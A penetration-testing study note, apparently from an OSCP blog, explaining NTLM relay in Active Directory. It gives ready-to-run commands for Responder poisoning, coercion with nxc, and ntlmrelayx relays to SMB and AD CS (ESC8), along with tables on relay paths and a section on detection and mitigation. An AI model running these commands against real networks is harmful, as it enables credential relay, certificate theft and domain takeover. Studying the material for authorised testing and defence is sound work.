---
lang: en
title: "NTLM relay: who can be relayed, and where"
date: 2026-12-27 11:10:00 +0100
categories: [OSCP Notes, Active Directory]
tags: [oscp, active-directory, ntlm, relay]
description: "Pick a target that does not require signing, get an authentication to arrive, and read what ntlmrelayx answers."
---

## When to use this

On an internal network, when a machine or a user can be brought to authenticate to you. No password is needed and nothing is cracked: the authentication is passed on to another machine while it is happening.

## Quick commands

Find the machines that accept unsigned SMB sessions, and see what the domain controller requires for LDAP:

```bash
nxc smb 10.10.10.0/24 --gen-relay-list targets.txt
nxc ldap 10.10.10.10 -u user -p 'password'
```

Start the relay toward them. The second form keeps sessions open for later use:

```bash
impacket-ntlmrelayx -tf targets.txt -smb2support
impacket-ntlmrelayx -tf targets.txt -smb2support -socks
impacket-ntlmrelayx -t http://ca01.corp.local/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
```

Then make an authentication arrive, by listening to the network or by causing it:

```bash
nxc smb 10.10.10.10 -u user -p 'password' -M coerce_plus
nxc smb 10.10.10.10 -u user -p 'password' -M coerce_plus -o LISTENER=10.10.14.5
```

## How it works

NTLM proves that a client knows a secret, but says nothing about which server the proof was meant for. A machine in the middle forwards the messages and ends up with a session in the client's name. **Signing** and **channel binding** close this gap, because the relay does not have the key.

### From where to where

| Received | Relayed to | Works if |
|---|---|---|
| SMB or HTTP | SMB | the target does not require signing |
| HTTP (WebDAV, proxy) | LDAP | the controller does not require signing |
| HTTP | LDAPS | no channel binding |
| SMB or HTTP | AD CS over HTTP (ESC8) | web enrollment without channel binding |
| SMB | LDAP | normally **refused**: the SMB client asks for signing, and the MIC protects this request |

The last line explains many failures. To reach LDAP, you need an authentication over HTTP, for example from a machine where the WebClient service runs.

An authentication can never go back to the machine it came from (MS08-068). You need at least two machines.

### Making the authentication arrive

**Without an account**, answer name requests that nobody answers (LLMNR, NBT-NS). Look first, without answering:

```bash
sudo responder -I eth0 -A
```

Then answer, after turning off the servers that would take the place of ntlmrelayx:

```bash
sudo sed -i -E 's/^(SMB|HTTP) *= *On/\1 = Off/' /etc/responder/Responder.conf
sudo responder -I eth0
```

**With an account**, coercion asks a server to contact you. The module above first lists the methods that work, then uses them. It is the **machine account** that answers.

### What the relayed account is worth

| Relayed account | To SMB | To LDAP | To AD CS |
|---|---|---|---|
| Local administrator of the target | SAM dump, commands | | |
| Standard user | little | domain information | certificate for this user |
| Machine account | little | delegation on itself | certificate for this machine |
| Domain controller | | | certificate, then replication |

### Reading the output

- `SUCCEED`, then a dump: the account was administrator there.
- `SUCCEED`, then an access error: the relay works, the account is not worth anything on this machine.
- `FAILED`: signing, or an account that this machine does not know.
- Nothing: no authentication arrives. Check your firewall and the servers already listening on ports 80 and 445.

## Common mistakes

- **Leaving SMB and HTTP on in Responder.** It captures the response instead of leaving it to the relay.
- **Choosing the domain controller as an SMB target.** It requires signing by default.
- **Trying to pass a NetNTLMv2 response as a hash.** It can be cracked or relayed live, nothing else.
- **Poisoning without limits.** Real users lose access to resources. Restrict the scope with the `RespondTo` option.

## Detection and mitigation

- Require SMB signing everywhere, LDAP signing and channel binding on controllers. Recent versions of Windows do part of this by default: check, do not assume.
- Disable LLMNR and NBT-NS, the print spooler on controllers, and WebClient where it is not used.
- On AD CS, remove web enrollment over HTTP, and enable Extended Protection for Authentication.
- Reduce NTLM, starting with auditing. In event 4624, look for an NTLM logon of a machine account coming from an address that is not its own.

## References

- [impacket](https://github.com/fortra/impacket)
- [SMB signing (Microsoft)](https://learn.microsoft.com/windows-server/storage/file-server/smb-signing-overview)
- [MITRE ATT&CK T1557.001: LLMNR/NBT-NS Poisoning and SMB Relay](https://attack.mitre.org/techniques/T1557/001/)
